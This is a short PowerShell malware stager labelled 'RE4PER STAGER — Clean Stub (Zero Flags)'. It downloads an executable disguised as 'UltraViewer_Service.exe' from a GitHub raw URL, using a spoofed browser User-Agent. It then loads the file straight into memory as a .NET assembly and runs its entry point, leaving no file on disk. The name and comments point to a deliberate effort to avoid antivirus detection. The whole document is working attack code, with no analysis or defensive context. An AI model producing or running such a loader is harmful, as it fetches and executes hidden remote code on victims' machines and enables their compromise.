# ============================================================
# RE4PER STAGER — Clean Stub (Zero Flags)
# ============================================================

$LoaderUrl = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/UltraViewer_Service.exe"

# 1. Download Loader to Memory
$wc = New-Object System.Net.WebClient
$wc.Headers.Add("User-Agent", "Mozilla/5.0")
$loaderBytes = $wc.DownloadData($LoaderUrl)

# 2. Load into RAM
$assembly = [System.Reflection.Assembly]::Load($loaderBytes)
$entryPoint = $assembly.EntryPoint

# 3. FIXED INVOCATION: Pass absolutely NO arguments
$entryPoint.Invoke($null, $null)

[System.Environment]::Exit(0)
